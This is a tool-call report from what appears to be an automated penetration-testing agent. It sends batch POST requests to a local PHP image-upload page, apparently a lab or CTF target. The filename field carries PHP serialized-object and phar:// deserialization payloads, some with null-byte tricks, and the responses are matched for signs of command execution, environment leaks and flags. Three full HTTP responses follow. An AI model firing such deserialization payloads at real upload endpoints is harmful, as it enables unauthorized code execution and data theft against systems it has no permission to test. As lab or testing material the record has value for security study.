# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-5
- **Identifier**: deserialization_payload_test
- **Call ID**: 3KfR0ToKx4R1LXofS1JjeELRy6D

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
concurrent: 3
delay-seconds: 0
https: auto
max-body-size: 4096
method: POST
packet: |-
    POST /index.php HTTP/1.1
    Host: 127.0.0.1:32826
    Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW
    User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36

    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="userfile"; filename="{{PATH}}"
    Content-Type: image/png

    PNG
    ------WebKitFormBoundary7MA4YWxkTrZu0gW
    Content-Disposition: form-data; name="submit"

    Upload Image
    ------WebKitFormBoundary7MA4YWxkTrZu0gW--
paths: |-
    O:4:"Test":0:{}.png
    phar://upload/test.png/test.png
    phar://test.png%00
redirect-times: 0
regexp-match: uid=|FLAG=|PATH=|HOME=|php_uname|array\(|string\(
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 3
[info] Concurrency: 3, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [1/3] O:4:"Test":0:{}.png -> Status: 200, Size: 558 bytes
[info] [3/3] phar://test.png%00 -> Status: 200, Size: 561 bytes
[info] [2/3] phar://upload/test.png/test.png -> Status: 200, Size: 565 bytes
[info] === Batch Request Summary ===
[info] Total: 3, Success: 3, Filtered: 0, Errors: 0
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3689307839.txt
[info] === Batch HTTP Request Results ===
Total Requests: 3
Successful: 3
Filtered: 0
Errors: 0

--- Request #1 ---
Path: O:4:"Test":0:{}.png
Status: 200
Size: 558 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 10 Dec 2026 02:53:32 GMT
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.1.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 558

<!doctype html>
<html>
  <head>
    <title>Image Upload</title>
  </head>
  <body style="background-color:#B3C8CF">
    <div align="center"><img src="upload/php}.png"></div>    <div align="center" style="background-color:#FFFFFF">
      <form action="index.php" method="post" enctype="multipart/form-data">
        <input type="file" name="userfile" id="userfile"><br/>
        <input type="submit" value="Upload Image" name="submit">
      </form>
    File is valid, and was successfully uploaded <a href='upload/O:4:'>here</a>.
    </div>
  </body>
</html>

--- Request #3 ---
Path: phar://test.png%00
Status: 200
Size: 561 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 10 Dec 2026 02:53:32 GMT
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.1.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 561

<!doctype html>
<html>
  <head>
    <title>Image Upload</title>
  </head>
  <body style="background-color:#B3C8CF">
    <div align="center"><img src="upload/O:4:"></div>    <div align="center" style="background-color:#FFFFFF">
      <form action="index.php" method="post" enctype="multipart/form-data">
        <input type="file" name="userfile" id="userfile"><br/>
        <input type="submit" value="Upload Image" name="submit">
      </form>
    File is valid, and was successfully uploaded <a href='upload/test.png%00'>here</a>.
    </div>
  </body>
</html>

--- Request #2 ---
Path: phar://upload/test.png/test.png
Status: 200
Size: 565 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
Date: Thu, 10 Dec 2026 02:53:32 GMT
Server: Apache/2.4.38 (Debian)
X-Powered-By: PHP/7.1.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 565

<!doctype html>
<html>
  <head>
    <title>Image Upload</title>
  </head>
  <body style="background-color:#B3C8CF">
    <div align="center"><img src="upload/test.png%00"></div>    <div align="center" style="background-color:#FFFFFF">
      <form action="index.php" method="post" enctype="multipart/form-data">
        <input type="file" name="userfile" id="userfile"><br/>
        <input type="submit" value="Upload Image" name="submit">
      </form>
    File is valid, and was successfully uploaded <a href='upload/test.png'>here</a>.
    </div>
  </body>
</html>


[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 1      O:4:"Test":0:{}.png                                200      558       
[info] 3      phar://test.png%00                                 200      561       
[info] 2      phar://upload/test.png/test.png                    200      565       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
